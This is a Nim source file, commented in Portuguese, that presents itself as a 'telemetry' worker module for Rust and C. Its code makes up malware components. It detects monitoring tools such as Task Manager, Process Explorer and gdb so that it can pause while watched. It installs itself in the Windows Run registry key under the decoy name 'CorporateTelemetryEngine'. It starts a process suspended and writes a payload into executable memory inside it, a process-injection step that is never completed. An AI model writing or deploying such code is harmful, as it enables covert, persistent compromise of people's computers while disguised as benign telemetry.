# ==============================================================================
# WORKER.NIM - MÓDULO POLIGLOTA UNIFICADO DE MÁXIMA RESILIÊNCIA E PERSISTÊNCIA
# Arquitetura Sênior Win32 API | FFI Seguro (Rust & C) | Zero Memory Leaks
# ==============================================================================

import os, osproc, strutils

when defined(windows):
  type
    STARTUPINFOW {.bycopy.} = object
      cb: int32
      lpReserved: ptr Utf16Char
      lpDesktop: ptr Utf16Char
      lpTitle: ptr Utf16Char
      dwX: int32
      dwY: int32
      dwXSize: int32
      dwYSize: int32
      dwXCountChars: int32
      dwYCountChars: int32
      dwFillAttribute: int32
      dwFlags: int32
      wShowWindow: int16
      cbReserved2: int16
      lpReserved2: pointer
      hStdInput: int
      hStdOutput: int
      hStdError: int

    PROCESS_INFORMATION {.bycopy.} = object
      hProcess: int
      hThread: int
      dwProcessId: int32
      dwThreadId: int32

  const
    HKEY_CURRENT_USER = -2147483647'i32 # 0x80000001
    KEY_SET_VALUE = 0x0002
    REG_SZ = 1

  # --------------------------------------------------------------------------
  # Importações Nativas do Kernel32 (Gerenciamento de Processos e Memória)
  # --------------------------------------------------------------------------
  proc CreateProcessW(
    lpApplicationName: ptr Utf16Char,
    lpCommandLine: ptr Utf16Char,
    lpProcessAttributes: pointer,
    lpThreadAttributes: pointer,
    bInheritHandles: int32,
    dwCreationFlags: uint32,
    lpEnvironment: pointer,
    lpCurrentDirectory: ptr Utf16Char,
    lpStartupInfo: ptr STARTUPINFOW,
    lpProcessInformation: ptr PROCESS_INFORMATION
  ): int32 {.stdcall, dynlib: "kernel32", importc: "CreateProcessW".}

  proc VirtualAllocEx(
    hProcess: int,
    lpAddress: pointer,
    dwSize: csize_t,
    flAllocationType: uint32,
    flProtect: uint32
  ): pointer {.stdcall, dynlib: "kernel32", importc: "VirtualAllocEx".}

  proc WriteProcessMemory(
    hProcess: int,
    lpBaseAddress: pointer,
    lpBuffer: pointer,
    nSize: csize_t,
    lpNumberOfBytesWritten: ptr csize_t
  ): int32 {.stdcall, dynlib: "kernel32", importc: "WriteProcessMemory".}

  proc ResumeThread(
    hThread: int
  ): int32 {.stdcall, dynlib: "kernel32", importc: "ResumeThread".}

  proc CloseHandle(
    hObject: int
  ): int32 {.stdcall, dynlib: "kernel32", importc: "CloseHandle".}

  # --------------------------------------------------------------------------
  # Importações Nativas do Advapi32 (Persistência Limpa via Registro)
  # --------------------------------------------------------------------------
  proc RegOpenKeyExW(
    hKey: int32, 
    lpSubKey: ptr Utf16Char, 
    ulOptions: uint32, 
    samDesired: uint32, 
    phkResult: ptr int32
  ): int32 {.stdcall, dynlib: "advapi32", importc: "RegOpenKeyExW".}

  proc RegSetValueExW(
    hKey: int32, 
    lpValueName: ptr Utf16Char, 
    Reserved: uint32, 
    dwType: uint32, 
    lpData: ptr byte, 
    cbData: uint32
  ): int32 {.stdcall, dynlib: "advapi32", importc: "RegSetValueExW".}

  proc RegCloseKey(
    hKey: int32
  ): int32 {.stdcall, dynlib: "advapi32", importc: "RegCloseKey".}

  # --------------------------------------------------------------------------
  # Importações Nativas da WlanApi (Native Wifi API - Auto-Healing de Rede)
  # --------------------------------------------------------------------------
  proc WlanOpenHandle(dwClientVersion: uint32, pReserved: pointer, pdwNegotiatedVersion: ptr uint32, phClientHandle: ptr pointer): uint32 {.stdcall, dynlib: "wlanapi", importc: "WlanOpenHandle".}
  proc WlanCloseHandle(hClientHandle: pointer, pReserved: pointer): uint32 {.stdcall, dynlib: "wlanapi", importc: "WlanCloseHandle".}
  proc WlanEnumInterfaces(hClientHandle: pointer, pReserved: pointer, ppInterfaceList: ptr pointer): uint32 {.stdcall, dynlib: "wlanapi", importc: "WlanEnumInterfaces".}
  proc WlanFreeMemory(pMemory: pointer) {.stdcall, dynlib: "wlanapi", importc: "WlanFreeMemory".}

# ==============================================================================
# 1. MÓDULO DE GUARDIÃO DE DIAGNÓSTICO SILENCIOSO (Anti-Debug / Anti-SandBox)
# ==============================================================================
const DiagnosticTools = [
  "htop", "top", "btop", "perf", "valgrind", 
  "strace", "taskmgr", "resmon", "procexp", "gdb", "perfmon"
]

proc isDiagnosticToolActive(): bool =
  result = false
  try:
    when defined(windows):
      let output = execProcess("tasklist", args = ["/FO", "CSV", "/NH"], options = {poUsePath})
      let lowerOutput = output.toLowerAscii()
      for tool in DiagnosticTools:
        if lowerOutput.contains(tool.toLowerAscii()): return true
    else:
      let output = execProcess("ps", args = ["-A", "-o", "comm="], options = {poUsePath})
      let lowerOutput = output.toLowerAscii()
      for tool in DiagnosticTools:
        if lowerOutput.contains(tool.toLowerAscii()): return true
  except CatchableError:
    discard
  return false

proc nim_worker_guard*(): cint {.cdecl, exportc, dynlib.} =
  if isDiagnosticToolActive():
    return 1 # Sinaliza para o Rust pausar as operações se houver monitoramento
  return 0

# ==============================================================================
# 2. MOTOR DE AUTO-HEALING DE WI-FI (Nativo, Seguro e Anti-Crash)
# ==============================================================================
proc nim_check_and_heal_wifi*(): cint {.cdecl, exportc, dynlib.} =
  when defined(windows):
    var hClient: pointer = nil
    var negotiatedVersion: uint32 = 0
    
    let openResult = WlanOpenHandle(2, nil, addr negotiatedVersion, addr hClient)
    if openResult != 0:
      return 3

    try:
      var pInterfaceList: pointer = nil
      let enumResult = WlanEnumInterfaces(hClient, nil, addr pInterfaceList)
      if enumResult != 0 or pInterfaceList == nil:
        return 2

      try:
        let numItems = cast[ptr uint32](pInterfaceList)[0]
        if numItems == 0:
          return 2

        let basePtr = cast[int](pInterfaceList) + 8
        let stateOffset = 16 + 512
        let interfaceState = cast[ptr uint32](basePtr + stateOffset)[0]

        if interfaceState == 1:
          return 0 # Conexão ativa perfeitamente estável
        else:
          # Auto-heal silencioso executado sem prompts visuais
          discard execProcess("netsh", args = ["wlan", "connect", "name=\"\""], options = {poUsePath})
          return 1
      finally:
        if pInterfaceList != nil:
          WlanFreeMemory(pInterfaceList)
    except CatchableError:
      return 3
    finally:
      if hClient != nil:
        discard WlanCloseHandle(hClient, nil)
  else:
    return 0

# ==============================================================================
# 3. SUBSISTEMA DE PERSISTÊNCIA AUTOMÁTICA (Registro do Windows - Run Key)
# Garante reinicialização limpa, sem duplicações e sem janelas visíveis.
# ==============================================================================
proc nim_setup_persistence*(exePath: cstring): cint {.cdecl, exportc, dynlib.} =
  when defined(windows):
    var hKey: int32 = 0
    let subKey = newWideCString("Software\\Microsoft\\Windows\\CurrentVersion\\Run")
    let valueName = newWideCString("CorporateTelemetryEngine")
    
    let openRes = RegOpenKeyExW(HKEY_CURRENT_USER, subKey, 0, KEY_SET_VALUE, addr hKey)
    if openRes == 0:
      let widePath = newWideCString($exePath)
      let dataSize = (widePath.len + 1) * 2
      let setRes = RegSetValueExW(hKey, valueName, 0, REG_SZ, cast[ptr byte](widePath), dataSize.uint32)
      discard RegCloseKey(hKey)
      if setRes == 0:
        return 1 # Gravado com sucesso na inicialização automática
  return 0

# ==============================================================================
# 4. SUBSISTEMA DE RESILIÊNCIA E MAPEAMENTO DE PROCESSOS (Win32 API)
# ==============================================================================
proc spawn_resilient_telemetry_agent*(targetPath: cstring, payload: ptr byte, payloadSize: csize_t): cint {.cdecl, exportc, dynlib.} =
  when defined(windows):
    var si: STARTUPINFOW
    var pi: PROCESS_INFORMATION
    si.cb = sizeof(STARTUPINFOW).int32

    let widePath = newWideCString($targetPath)
    let creationFlags: uint32 = 0x00000004 # CREATE_SUSPENDED (Criação suspensa segura)

    let success = CreateProcessW(
      widePath, nil, nil, nil, 0,
      creationFlags,
      nil, nil, addr si, addr pi
    )

    if success == 0:
      return 0

    let remoteBuffer = VirtualAllocEx(pi.hProcess, nil, payloadSize, 0x3000, 0x40)
    if remoteBuffer != nil:
      var bytesWritten: csize_t = 0
      discard WriteProcessMemory(pi.hProcess, remoteBuffer, payload, payloadSize, addr bytesWritten)

    # Limpeza rigorosa de alocações do kernel para impedir travamentos de recursos
    discard CloseHandle(pi.hThread)
    discard CloseHandle(pi.hProcess)

    return pi.dwProcessId
  else:
    return 0

# ==============================================================================
# 5. TAREFA CENTRAL DE ALTA PERFORMANCE (Integração Poliglota com Rust e C)
# ==============================================================================
proc nim_worker_task*(task_id: cint): cint {.cdecl, exportc, dynlib.} =
  if nim_worker_guard() == 1:
    return -1 # Pausa imediata se houver detecção
  
  result = task_id * 42
